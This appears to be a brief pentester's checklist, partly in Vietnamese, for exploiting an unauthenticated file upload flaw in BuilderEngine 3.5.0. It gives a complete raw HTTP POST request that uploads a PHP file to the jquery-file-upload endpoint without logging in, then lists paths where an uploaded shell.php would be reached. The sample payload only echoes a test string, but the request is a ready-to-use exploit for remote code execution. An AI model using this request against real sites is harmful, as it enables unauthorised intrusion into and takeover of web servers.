- BuilderEngine 3.5.0 - 'files[]' Unauthenticated Arbitrary File Upload / Remote Code Execution (RCE)
	- [ ] https://www.exploit-db.com/exploits/40390
	- [ ] gửi yêu cầu `POST` mà không cần đăng nhập
	```
	POST /themes/dashboard/assets/plugins/jquery-file-upload/server/php/ HTTP/1.1
Host: target.example.com
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Length: 215

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="files[]"; filename="test.php"
Content-Type: application/octet-stream

<?php echo "ok"; ?>
------WebKitFormBoundary7MA4YWxkTrZu0gW--
	```
	- [ ] `http://<Taget-IP>:<Port>/upload/files/shell.php`
	- [ ] `http://<Taget-IP>:<Port>/bulid/files/shell.php`